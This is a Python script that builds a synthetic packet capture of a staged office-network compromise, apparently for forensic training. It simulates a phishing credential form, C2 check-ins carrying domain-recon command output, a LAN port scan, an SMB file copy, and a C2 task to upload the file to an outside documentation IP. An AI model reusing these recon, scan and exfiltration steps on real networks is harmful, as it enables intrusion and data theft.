#!/usr/bin/env python3
"""Generate files/incident.pcap: ~20 min of a small synthetic office network
where workstation WS-DEMO-21 (10.13.37.21) is phished, beacons to a C2,
scans the LAN, pulls a file from the file server over SMB and exfiltrates it.

Everything is synthetic: RFC1918 + documentation IPs, .test domains, fake people.
No executable or malware-like content anywhere (the downloaded zip holds a
plain decoy PDF). Deterministic (fixed seed).
Run inside a container with scapy:  python3 gen_pcap.py /out/incident.pcap
"""
import base64
import io
import struct
import sys
import zipfile
from datetime import datetime, timezone
import random

from scapy.all import Ether, IP, TCP, UDP, Raw, DNS, DNSQR, DNSRR, NTP, wrpcap

R = random.Random(20261103)
T0 = datetime(2026, 11, 3, 9, 12, 0, tzinfo=timezone.utc).timestamp()
END = T0 + 20 * 60

def rb(n):
    return bytes(R.getrandbits(8) for _ in range(n))

# ----------------------------------------------------------------- network
NET = "10.13.37."
GW = NET + "1"
FS = NET + "5"       # FS-DEMO-05 file server
DC = NET + "10"      # DC-DEMO-01 domain controller, DNS, NTP
VIC = NET + "21"     # WS-DEMO-21, user alex.demo
WS22 = NET + "22"    # WS-DEMO-22, user jamie.demo
WS23 = NET + "23"    # WS-DEMO-23
PRN = NET + "40"     # printer

PHISH_DOM, PHISH_IP = "demo-0ffice.test", "203.0.113.45"
C2_DOM, C2_IP = "cdn-telemetry-sync.test", "198.51.100.77"
EXFIL_IP = "203.0.113.99"

BENIGN = {
    "webmail.demo-office.test": "192.0.2.20",
    "news.example": "192.0.2.10",
    "updates.example": "192.0.2.30",
    "cdn.example": "192.0.2.40",
    "intranet.demo-office.test": "10.13.37.30",
}

MACS = {}
def mac(ip):
    if ip not in MACS:
        last = int(ip.split(".")[-1])
        MACS[ip] = "00:15:5d:0d:25:%02x" % last
    return MACS[ip]

def internal(ip):
    return ip.startswith(NET)

IPID = {}
def ipid(ip):
    IPID[ip] = (IPID.get(ip, R.randint(1000, 30000)) + R.randint(1, 3)) & 0xFFFF
    return IPID[ip]

def ttl(ip):
    if not internal(ip):
        return 52
    return 64 if ip in (GW, PRN) else 128

PKTS = []
_ctr = [0]
def emit(t, p):
    p.time = round(t, 6)
    _ctr[0] += 1
    PKTS.append((p.time, _ctr[0], p))

def ipl(src, dst):
    s = src if internal(src) else GW
    d = dst if internal(dst) else GW
    return Ether(src=mac(s), dst=mac(d)) / IP(src=src, dst=dst, ttl=ttl(src), id=ipid(src), flags="DF")

def rtt_for(a, b):
    if internal(a) and internal(b):
        return R.uniform(0.0003, 0.0009)
    return R.uniform(0.022, 0.038)

# ----------------------------------------------------------------- TCP
SYN_OPTS = [("MSS", 1460), ("NOP", None), ("WScale", 8), ("NOP", None), ("NOP", None), ("SAckOK", b"")]

class Sess:
    def __init__(self, cli, srv, dport, t, sport=None):
        self.c, self.s, self.dp = cli, srv, dport
        self.sp = sport or R.randint(49700, 64900)
        self.cseq = R.getrandbits(32)
        self.sseq = R.getrandbits(32)
        self.t = t
        self.rtt = rtt_for(cli, srv)

    def _p(self, t, from_c, flags, data=b"", opts=None, win=None):
        if from_c:
            src, dst, sp, dp, seq, ack = self.c, self.s, self.sp, self.dp, self.cseq, self.sseq
        else:
            src, dst, sp, dp, seq, ack = self.s, self.c, self.dp, self.sp, self.sseq, self.cseq
        tcp = TCP(sport=sp, dport=dp, flags=flags, seq=seq & 0xFFFFFFFF,
                  ack=(ack & 0xFFFFFFFF) if "A" in flags else 0,
                  window=win if win is not None else (64240 if "S" in flags else 1026),
                  options=opts or [])
        p = ipl(src, dst) / tcp
        if data:
            p = p / Raw(data)
        emit(t, p)

    def open(self):
        self._p(self.t, True, "S", opts=SYN_OPTS)
        self.cseq += 1
        self.t += self.rtt
        self._p(self.t, False, "SA", opts=SYN_OPTS, win=65535)
        self.sseq += 1
        self.t += 0.0002
        self._p(self.t, True, "A")
        return self

    def send(self, from_c, data, think=0.0):
        """Send data segmented at MSS; receiver ACKs every 2nd segment and at end."""
        self.t += think
        mss = 1460
        segs = [data[i:i + mss] for i in range(0, len(data), mss)]
        t = self.t
        for i, seg in enumerate(segs):
            last = i == len(segs) - 1
            self._p(t, from_c, "PA" if last else "A", seg)
            if from_c:
                self.cseq += len(seg)
            else:
                self.sseq += len(seg)
            if (i % 2 == 1) or last:
                at = t + self.rtt + (0.0 if not last else 0.0005)
                self._p(at, not from_c, "A")
                end = at
            t += 0.00012 if not internal(self.c if from_c else self.s) else 0.00004
        self.t = end
        return self

    def close(self, from_c=True):
        self.t += 0.001
        self._p(self.t, from_c, "FA")
        if from_c:
            self.cseq += 1
        else:
            self.sseq += 1
        self.t += self.rtt
        self._p(self.t, not from_c, "FA")
        if from_c:
            self.sseq += 1
        else:
            self.cseq += 1
        self.t += 0.0002
        self._p(self.t, from_c, "A")
        return self.t

# ----------------------------------------------------------------- UDP svc
def dns(t, cli, name, ip, ttl_s=300):
    sp = R.randint(49700, 64900)
    qid = R.getrandbits(16)
    q = ipl(cli, DC) / UDP(sport=sp, dport=53) / DNS(id=qid, rd=1, qd=DNSQR(qname=name, qtype="A"))
    emit(t, q)
    delay = R.uniform(0.0004, 0.002) if name.endswith("demo-office.test") else R.uniform(0.018, 0.045)
    r = ipl(DC, cli) / UDP(sport=53, dport=sp) / DNS(
        id=qid, qr=1, rd=1, ra=1, qd=DNSQR(qname=name, qtype="A"),
        an=DNSRR(rrname=name, type="A", ttl=ttl_s, rdata=ip))
    emit(t + delay, r)
    return t + delay

def ntp(t, cli):
    sp = 123
    q = ipl(cli, DC) / UDP(sport=sp, dport=123) / NTP(version=3, mode=3, stratum=0, poll=10,
                                                       sent=t + 2208988800)
    emit(t, q)
    d = R.uniform(0.0004, 0.0012)
    r = ipl(DC, cli) / UDP(sport=123, dport=sp) / NTP(version=3, mode=4, stratum=3, poll=10,
                                                       ref=t - 30 + 2208988800, orig=t + 2208988800,
                                                       recv=t + d / 2 + 2208988800, sent=t + d / 2 + 2208988800,
                                                       id="192.0.2.123")
    emit(t + d, r)

# ----------------------------------------------------------------- TLS
def ext(typ, data):
    return struct.pack(">HH", typ, len(data)) + data

def u16list(vals):
    b = b"".join(struct.pack(">H", v) for v in vals)
    return struct.pack(">H", len(b)) + b

def client_hello(sni, browser):
    sid = rb(32)
    sni_b = sni.encode()
    e_sni = ext(0, struct.pack(">HBH", len(sni_b) + 3, 0, len(sni_b)) + sni_b)
    e_ks = ext(51, struct.pack(">HHH", 36, 0x001d, 32) + rb(32))
    e_sv = ext(43, b"\x04\x03\x04\x03\x03")
    e_pskm = ext(45, b"\x01\x01")
    if browser:
        ciphers = [0x1301, 0x1302, 0x1303, 0xc02b, 0xc02f, 0xc02c, 0xc030, 0xcca9, 0xcca8,
                   0xc013, 0xc014, 0x009c, 0x009d, 0x002f, 0x0035]
        alpn = b"".join(bytes([len(p)]) + p for p in (b"h2", b"http/1.1"))
        exts = (e_sni + ext(23, b"") + ext(0xff01, b"\x00") + ext(10, u16list([0x001d, 0x0017, 0x0018]))
                + ext(11, b"\x01\x00") + ext(35, b"") + ext(16, struct.pack(">H", len(alpn)) + alpn)
                + ext(5, b"\x01\x00\x00\x00\x00")
                + ext(13, u16list([0x0403, 0x0804, 0x0401, 0x0503, 0x0805, 0x0501, 0x0806, 0x0601]))
                + ext(18, b"") + e_ks + e_pskm + e_sv + ext(27, b"\x02\x00\x02"))
    else:
        ciphers = [0x1302, 0x1301, 0x1303, 0xc02c, 0xc02b, 0xc030, 0xc02f, 0x009f, 0x009e, 0xc024,
                   0xc023, 0xc028, 0xc027, 0xc00a, 0xc009, 0xc014, 0xc013, 0x009d, 0x009c, 0x003d,
                   0x003c, 0x0035, 0x002f, 0x000a]
        exts = (e_sni + ext(10, u16list([0x001d, 0x0017, 0x0018])) + ext(11, b"\x01\x00")
                + ext(13, u16list([0x0804, 0x0805, 0x0806, 0x0401, 0x0501, 0x0201, 0x0403, 0x0503, 0x0203]))
                + ext(23, b"") + e_sv + e_ks + e_pskm)
    body = (b"\x03\x03" + rb(32) + bytes([32]) + sid + u16list(ciphers) + b"\x01\x00"
            + struct.pack(">H", len(exts)) + exts)
    hs = b"\x01" + len(body).to_bytes(3, "big") + body
    return b"\x16\x03\x01" + struct.pack(">H", len(hs)) + hs, sid

def server_hello(sid, cipher):
    exts = ext(43, b"\x03\x04") + ext(51, struct.pack(">HH", 0x001d, 32) + rb(32))
    body = (b"\x03\x03" + rb(32) + bytes([32]) + sid + struct.pack(">H", cipher) + b"\x00"
            + struct.pack(">H", len(exts)) + exts)
    hs = b"\x02" + len(body).to_bytes(3, "big") + body
    return b"\x16\x03\x03" + struct.pack(">H", len(hs)) + hs

CCS = b"\x14\x03\x03\x00\x01\x01"

def appdata(n):
    out = b""
    while n > 0:
        k = min(n, 16401)
        out += b"\x17\x03\x03" + struct.pack(">H", k) + rb(k)
        n -= k
    return out

def tls_session(t, cli, srv, sni, browser, req, resp, think=0.05):
    s = Sess(cli, srv, 443, t).open()
    ch, sid = client_hello(sni, browser)
    s.send(True, ch, 0.0005)
    s.send(False, server_hello(sid, 0x1301 if browser else 0x1302) + CCS
           + appdata(R.randint(2400, 3800) if browser else R.randint(1900, 2000)), 0.002)
    s.send(True, CCS + appdata(53) + appdata(req), 0.004)
    s.send(False, appdata(resp), think)
    return s.close(True)

# ----------------------------------------------------------------- HTTP
UA_BROWSER = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
              "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36 Edg/130.0.0.0")
UA_C2 = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) TelemetrySync/2.1"

def http_date(t):
    return datetime.fromtimestamp(t, timezone.utc).strftime("%a, %d %b %Y %H:%M:%S GMT")

def http(t, cli, srv, req_head, req_body, status, resp_headers, resp_body, think=0.03):
    s = Sess(cli, srv, 80, t).open()
    req = req_head.encode() + req_body
    s.send(True, req, 0.0005)
    head = f"HTTP/1.1 {status}\r\nDate: {http_date(s.t)}\r\nServer: nginx\r\n"
    for k, v in resp_headers:
        head += f"{k}: {v}\r\n"
    head += f"Content-Length: {len(resp_body)}\r\nConnection: close\r\n\r\n"
    s.send(False, head.encode() + resp_body, think)
    return s.close(False)

def req(method, path, host, ua, extra=(), body=b""):
    h = f"{method} {path} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: {ua}\r\n"
    for k, v in extra:
        h += f"{k}: {v}\r\n"
    if body or method in ("POST", "PUT"):
        h += f"Content-Length: {len(body)}\r\n"
    h += "Connection: close\r\n\r\n"
    return h

# ----------------------------------------------------------------- SMB2
def der_len(n):
    if n < 0x80:
        return bytes([n])
    b = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return bytes([0x80 | len(b)]) + b

def der(tag, body):
    return bytes([tag]) + der_len(len(body)) + body

OID_SPNEGO = bytes.fromhex("06062b0601050502")
OID_NTLM = bytes.fromhex("060a2b06010401823702020a")

def spnego_init(token=None):
    inner = der(0xA0, der(0x30, OID_NTLM))
    if token is not None:
        inner += der(0xA2, der(0x04, token))
    return der(0x60, OID_SPNEGO + der(0xA0, der(0x30, inner)))

def spnego_resp(state=None, token=None, mech=False):
    inner = b""
    if state is not None:
        inner += der(0xA0, bytes([0x0A, 1, state]))
    if mech:
        inner += der(0xA1, OID_NTLM)
    if token is not None:
        inner += der(0xA2, der(0x04, token))
    return der(0xA1, der(0x30, inner))

NTLM_VER = bytes.fromhex("0a00614a0000000f")

def u16(s):
    return s.encode("utf-16-le")

def ntlm_negotiate():
    return b"NTLMSSP\x00" + struct.pack("<II", 1, 0xE2088297) + b"\x00" * 16 + NTLM_VER

def filetime(t):
    return int((t + 11644473600) * 10_000_000)

def av_pairs(t, dom, host):
    out = b""
    for typ, val in ((2, u16(dom.upper())), (1, u16(host)), (4, u16("corp.demo-office.test")),
                     (3, u16(host.lower() + ".corp.demo-office.test")), (5, u16("corp.demo-office.test")),
                     (7, struct.pack("<Q", filetime(t)))):
        out += struct.pack("<HH", typ, len(val)) + val
    return out + b"\x00\x00\x00\x00"

def ntlm_challenge(t, host):
    tname = u16("DEMO")
    ti = av_pairs(t, "DEMO", host)
    off = 56
    return (b"NTLMSSP\x00" + struct.pack("<I", 2) + struct.pack("<HHI", len(tname), len(tname), off)
            + struct.pack("<I", 0xE2898215) + rb(8) + b"\x00" * 8
            + struct.pack("<HHI", len(ti), len(ti), off + len(tname)) + NTLM_VER + tname + ti)

def ntlm_auth(t, user, dom, ws, host):
    blob = (b"\x01\x01\x00\x00\x00\x00\x00\x00" + struct.pack("<Q", filetime(t)) + rb(8)
            + b"\x00" * 4 + av_pairs(t, dom, host) + b"\x00" * 4)
    nt = rb(16) + blob
    lm = b"\x00" * 24
    d, u, w, sk = u16(dom), u16(user), u16(ws), rb(16)
    off = 88
    fields, payload = b"", b""
    for item in (lm, nt, d, u, w, sk):
        fields += struct.pack("<HHI", len(item), len(item), off + len(payload))
        payload += item
    return (b"NTLMSSP\x00" + struct.pack("<I", 3) + fields + struct.pack("<I", 0xE2888215)
            + NTLM_VER + b"\x00" * 16 + payload)

def smb_hdr(cmd, mid, status=0, resp=False, tree=0, sess=0):
    return (b"\xfeSMB" + struct.pack("<HHIHHIIQIIQ", 64, 1, status, cmd, 1 if not resp else 32,
                                     1 if resp else 0, 0, mid, 0xFEFF, tree, sess) + b"\x00" * 16)

def nb(msg):
    return struct.pack(">I", len(msg)) + msg

class SMB:
    def __init__(self, t, cli, srv, srv_name, user, ws):
        self.s = Sess(cli, srv, 445, t).open()
        self.srv_name, self.user, self.ws, self.srvip = srv_name, user, ws, srv
        self.mid = 0
        self.sess = 0
        self.tree = 0
        self.fid = None

    def x(self, cmd, req_body, status, resp_body, think=0.0004, tree_req=None, tree_resp=None):
        tr = self.tree if tree_req is None else tree_req
        self.s.send(True, nb(smb_hdr(cmd, self.mid, 0, False, tr, self.sess) + req_body), think)
        trs = tr if tree_resp is None else tree_resp
        self.s.send(False, nb(smb_hdr(cmd, self.mid, status, True, trs, self.sess) + resp_body), 0.0003)
        self.mid += 1

    def login(self):
        t = self.s.t
        neg = (struct.pack("<HHHHI", 36, 4, 1, 0, 0x7F) + rb(16) + b"\x00" * 8
               + struct.pack("<4H", 0x0202, 0x0210, 0x0300, 0x0302))
        sec = spnego_init()
        negr = (struct.pack("<HHHH", 65, 1, 0x0302, 0) + rb(16)
                + struct.pack("<IIIIQQHHI", 0x2F, 8388608, 8388608, 8388608, filetime(t), 0, 128, len(sec), 0) + sec)
        self.x(0, neg, 0, negr)
        b1 = spnego_init(ntlm_negotiate())
        r1 = spnego_resp(1, ntlm_challenge(t, self.srv_name), True)
        self.x(1, struct.pack("<HBBIIHHQ", 25, 0, 1, 1, 0, 88, len(b1), 0) + b1,
               0xC0000016, struct.pack("<HHHH", 9, 0, 72, len(r1)) + r1)
        self.sess = R.getrandbits(48) | 0x0000100000000000
        b2 = spnego_resp(None, ntlm_auth(t, self.user, "DEMO", self.ws, self.srv_name))
        r2 = spnego_resp(0)
        self.x(1, struct.pack("<HBBIIHHQ", 25, 0, 1, 1, 0, 88, len(b2), 0) + b2,
               0, struct.pack("<HHHH", 9, 0, 72, len(r2)) + r2, think=0.002)

    def tree_connect(self, share, ok=True, think=0.3):
        path = u16(f"\\\\{self.srvip}\\{share}")
        body = struct.pack("<HHHH", 9, 0, 72, len(path)) + path
        if ok:
            tid = R.randint(1, 9)
            self.x(3, body, 0, struct.pack("<HBBIII", 16, 1, 0, 0, 0, 0x001F01FF), think, 0, tid)
            self.tree = tid
        else:
            self.x(3, body, 0xC0000022, struct.pack("<HBBI", 9, 0, 0, 0) + b"\x00", think, 0, 0)

    def read_file(self, name, data, t_mod):
        nm = u16(name)
        body = (struct.pack("<HBBIQQIIIIIHHII", 57, 0, 0, 2, 0, 0, 0x00120089, 0, 7, 1, 0x40, 120, len(nm), 0, 0)
                + nm)
        fid = rb(16)
        ft = filetime(t_mod)
        alloc = (len(data) + 4095) // 4096 * 4096
        resp = (struct.pack("<HBBIQQQQQQII", 89, 0, 0, 1, ft, ft, ft, ft, alloc, len(data), 0x20, 0)
                + fid + struct.pack("<II", 0, 0))
        self.x(5, body, 0, resp, think=0.4)
        off = 0
        while off < len(data):
            chunk = data[off:off + 65536]
            rq = struct.pack("<HBBIQ", 49, 0x50, 0, len(chunk), off) + fid + struct.pack("<IIIHH", 0, 0, 0, 0, 0) + b"\x00"
            rs = struct.pack("<HBBIII", 17, 0x50, 0, len(chunk), 0, 0) + chunk
            self.x(8, rq, 0, rs, think=0.0006)
            off += len(chunk)
        self.x(6, struct.pack("<HHI", 24, 0, 0) + fid, 0,
               struct.pack("<HHIQQQQQQI", 60, 0, 0, 0, 0, 0, 0, 0, 0, 0))

    def logoff(self):
        self.x(4, struct.pack("<HH", 4, 0), 0, struct.pack("<HH", 4, 0), think=0.5)
        self.tree = 0
        self.x(2, struct.pack("<HH", 4, 0), 0, struct.pack("<HH", 4, 0))
        return self.s.close(True)

# ----------------------------------------------------------------- content
def make_pdf(text_lines):
    objs = []
    stream = "BT /F1 14 Tf 72 760 Td 18 TL " + " ".join(f"({l}) '" for l in text_lines) + " ET"
    objs.append("<< /Type /Catalog /Pages 2 0 R >>")
    objs.append("<< /Type /Pages /Kids [3 0 R] /Count 1 >>")
    objs.append("<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Resources << /Font << /F1 5 0 R >> >> /Contents 4 0 R >>")
    objs.append(f"<< /Length {len(stream)} >>\nstream\n{stream}\nendstream")
    objs.append("<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>")
    out = b"%PDF-1.4\n"
    offs = []
    for i, o in enumerate(objs, 1):
        offs.append(len(out))
        out += f"{i} 0 obj\n{o}\nendobj\n".encode()
    xref = len(out)
    out += f"xref\n0 {len(objs) + 1}\n0000000000 65535 f \n".encode()
    for o in offs:
        out += f"{o:010d} 00000 n \n".encode()
    out += f"trailer\n<< /Size {len(objs) + 1} /Root 1 0 R >>\nstartxref\n{xref}\n%%EOF\n".encode()
    return out

PDF = make_pdf(["Invoice 2026-114", "Demo Office Supplies (fictional)", "Amount due: EUR 1,240.00",
                "Synthetic decoy document for a training demo."])
zbuf = io.BytesIO()
with zipfile.ZipFile(zbuf, "w", zipfile.ZIP_DEFLATED) as z:
    zi = zipfile.ZipInfo("Invoice_2026-114.pdf", date_time=(2026, 11, 3, 8, 55, 12))
    zi.compress_type = zipfile.ZIP_DEFLATED
    z.writestr(zi, PDF)
ZIP = zbuf.getvalue()

R7 = random.Random(7)
SEVENZ = b"7z\xbc\xaf\x27\x1c\x00\x04" + bytes(R7.getrandbits(8) for _ in range(307200 - 8))

RECON1 = """[checkin] agent=a7f3c2 v=2.1
hostname: WS-DEMO-21
whoami: demo\\alex.demo
user sid: S-1-5-21-1111111111-2222222222-3333333333-1121
os: Windows 11 Pro 10.0.22631
domain: corp.demo-office.test
ipconfig: 10.13.37.21/24 gw 10.13.37.1 dns 10.13.37.10
privileges: SeShutdownPrivilege SeChangeNotifyPrivilege SeUndockPrivilege SeIncreaseWorkingSetPrivilege
groups: DEMO\\Domain Users, DEMO\\Finance-RW, BUILTIN\\Users
"""
RECON2 = """[recon] agent=a7f3c2
> nltest /dclist:corp.demo-office.test
    DC-DEMO-01.corp.demo-office.test [PDC] 10.13.37.10
> net group "Domain Admins" /domain
    Administrator    da.demo    svc-backup
> net view \\\\10.13.37.5
    Finance    Disk
    Shared     Disk
    IT$        Disk
"""
RECON3 = """[result] agent=a7f3c2 task=portscan
10.13.37.1    445/closed 3389/closed
10.13.37.5    445/open   3389/closed
10.13.37.10   445/open   3389/open
10.13.37.22   445/open   3389/closed
10.13.37.23   445/closed 3389/open
[result] task=smb
\\\\10.13.37.5\\ADMIN$  ACCESS_DENIED
\\\\10.13.37.5\\Finance OK
copied \\\\10.13.37.5\\Finance\\Q4\\backup_q4.7z 307200 bytes
"""
TASKS = [
    '{"id":"a7f3c2","status":"ok","sleep":60,"task":"%s"}' % base64.b64encode(b"recon domain").decode(),
    '{"id":"a7f3c2","status":"ok","sleep":60,"task":"%s"}' % base64.b64encode(b"portscan 10.13.37.0/24 445,3389").decode(),
    '{"id":"a7f3c2","status":"ok","sleep":60,"task":"%s"}' % base64.b64encode(
        b"upload backup_q4.7z http://203.0.113.99/upload/").decode(),
]

# ----------------------------------------------------------------- scenario
def background():
    hosts = [VIC, WS22, WS23]
    # NTP every ~5 min per host
    for h in hosts + [FS]:
        t = T0 + R.uniform(5, 120)
        while t < END - 5:
            ntp(t, h)
            t += R.uniform(280, 330)
    # web browsing (HTTPS) mix
    t = T0 + 2
    names = ["webmail.demo-office.test", "news.example", "updates.example", "cdn.example"]
    while t < END - 20:
        h = R.choice(hosts)
        n = R.choice(names)
        d = dns(t, h, n, BENIGN[n])
        tls_session(d + 0.001, h, BENIGN[n], n, True, R.randint(300, 900), R.randint(2000, 40000),
                    think=R.uniform(0.04, 0.2))
        t += R.uniform(25, 70)
    # intranet over plain HTTP (no credentials)
    for tt in (T0 + 95, T0 + 610, T0 + 1020):
        h = R.choice([WS22, WS23])
        d = dns(tt, h, "intranet.demo-office.test", BENIGN["intranet.demo-office.test"])
        body = b"<html><body><h1>Demo Office intranet</h1><p>Canteen menu and room bookings.</p></body></html>"
        http(d + 0.001, h, BENIGN["intranet.demo-office.test"],
             req("GET", "/", "intranet.demo-office.test", UA_BROWSER, [("Accept", "text/html")]), b"",
             "200 OK", [("Content-Type", "text/html")], body)
    # normal file-share use by WS-DEMO-22
    sm = SMB(T0 + 200, WS22, FS, "FS-DEMO-05", "jamie.demo", "WS-DEMO-22")
    sm.login()
    sm.tree_connect("Shared")
    sm.logoff()

def phishing():
    t = T0 + 115  # 09:13:55 victim reading webmail
    d = dns(t, VIC, "webmail.demo-office.test", BENIGN["webmail.demo-office.test"])
    tls_session(d + 0.001, VIC, BENIGN["webmail.demo-office.test"], "webmail.demo-office.test", True, 620, 18000)
    t = T0 + 130.4  # 09:14:10 clicks link
    d = dns(t, VIC, PHISH_DOM, PHISH_IP, 300)
    page = (b"<html><head><title>Demo Office - Invoice portal</title></head><body>"
            b"<h2>Invoice 2026-114 is ready</h2><p>Sign in with your Demo Office account to view it.</p>"
            b"<form method='POST' action='/invoices/login'><input name='username'>"
            b"<input type='password' name='password'><button>Sign in</button></form></body></html>")
    e = http(d + 0.001, VIC, PHISH_IP,
             req("GET", "/invoices/view?id=INV-2026-114", PHISH_DOM, UA_BROWSER,
                 [("Accept", "text/html"), ("Referer", "https://webmail.demo-office.test/")]), b"",
             "200 OK", [("Content-Type", "text/html")], page)
    body = b"username=alex.demo%40demo-office.test&password=Autumn-Demo-2026%21"
    t = T0 + 155.2  # 09:14:35
    e = http(t, VIC, PHISH_IP,
             req("POST", "/invoices/login", PHISH_DOM, UA_BROWSER,
                 [("Content-Type", "application/x-www-form-urlencoded"),
                  ("Referer", f"http://{PHISH_DOM}/invoices/view?id=INV-2026-114")], body), body,
             "302 Found", [("Location", "/invoices/download/invoice.zip"), ("Content-Type", "text/html")], b"")
    http(e + 0.15, VIC, PHISH_IP,
         req("GET", "/invoices/download/invoice.zip", PHISH_DOM, UA_BROWSER,
             [("Referer", f"http://{PHISH_DOM}/invoices/view?id=INV-2026-114")]), b"",
         "200 OK", [("Content-Type", "application/zip"),
                    ("Content-Disposition", 'attachment; filename="invoice.zip"')], ZIP)

def c2_post(t, recon, task):
    d = dns(t, VIC, C2_DOM, C2_IP, 60)
    body = base64.b64encode(recon.encode())
    return http(d + 0.001, VIC, C2_IP,
                req("POST", "/api/v2/telemetry", C2_DOM, UA_C2,
                    [("Content-Type", "application/octet-stream"), ("Accept", "*/*")], body), body,
                "200 OK", [("Content-Type", "application/json")], task.encode())

def beacons():
    t = T0 + 270.0 + 60  # first TLS beacon 09:17:30
    n = 0
    while t < END - 10:
        d = dns(t, VIC, C2_DOM, C2_IP, 60)
        tls_session(d + 0.001, VIC, C2_IP, C2_DOM, False, R.randint(196, 212), R.randint(118, 126),
                    think=R.uniform(0.08, 0.12))
        n += 1
        t += 60 + R.uniform(-3, 3)

def attack():
    c2_post(T0 + 210.7, RECON1, TASKS[0])          # 09:15:30 first check-in
    c2_post(T0 + 425.3, RECON2, TASKS[1])          # 09:19:05 domain recon, gets scan task
    # SYN scan 09:21:05
    t = T0 + 545.0
    open_ = {(FS, 445), (DC, 445), (DC, 3389), (WS22, 445), (WS23, 3389)}
    alive = {GW, FS, DC, WS22, WS23, "10.13.37.30", PRN}
    for last in range(1, 255):
        tgt = NET + str(last)
        if tgt == VIC:
            continue
        for port in (445, 3389):
            sp = R.randint(40000, 60000)
            seq = R.getrandbits(32)
            emit(t, ipl(VIC, tgt) / TCP(sport=sp, dport=port, flags="S", seq=seq, window=1024,
                                         options=[("MSS", 1460)]))
            rt = t + R.uniform(0.0003, 0.0008)
            if tgt in alive:
                if (tgt, port) in open_:
                    sseq = R.getrandbits(32)
                    emit(rt, ipl(tgt, VIC) / TCP(sport=port, dport=sp, flags="SA", seq=sseq, ack=seq + 1,
                                                  window=65535, options=[("MSS", 1460)]))
                    emit(rt + 0.0001, ipl(VIC, tgt) / TCP(sport=sp, dport=port, flags="R", seq=seq + 1, window=0))
                else:
                    emit(rt, ipl(tgt, VIC) / TCP(sport=port, dport=sp, flags="RA", seq=0, ack=seq + 1, window=0))
            t += R.uniform(0.002, 0.004)
    # SMB lateral movement 09:22:40
    sm = SMB(T0 + 640.2, VIC, FS, "FS-DEMO-05", "alex.demo", "WS-DEMO-21")
    sm.login()
    sm.tree_connect("ADMIN$", ok=False)
    sm.tree_connect("C$", ok=False, think=0.6)
    sm.tree_connect("Finance", ok=True, think=1.1)
    sm.read_file("Q4\\backup_q4.7z", SEVENZ, T0 - 86400 * 2)
    sm.logoff()
    c2_post(T0 + 690.4, RECON3, TASKS[2])          # 09:23:30 report + exfil task
    # exfil 09:26:12
    http(T0 + 852.6, VIC, EXFIL_IP,
         req("PUT", "/upload/backup_q4.7z", EXFIL_IP, "curl/8.9.1",
             [("Accept", "*/*"), ("Content-Type", "application/octet-stream")], SEVENZ), SEVENZ,
         "201 Created", [("Content-Type", "text/plain")], b"stored\n")

background()
phishing()
beacons()
attack()

PKTS.sort(key=lambda x: (x[0], x[1]))
wrpcap(sys.argv[1] if len(sys.argv) > 1 else "incident.pcap", [p for _, _, p in PKTS])
print("packets:", len(PKTS))
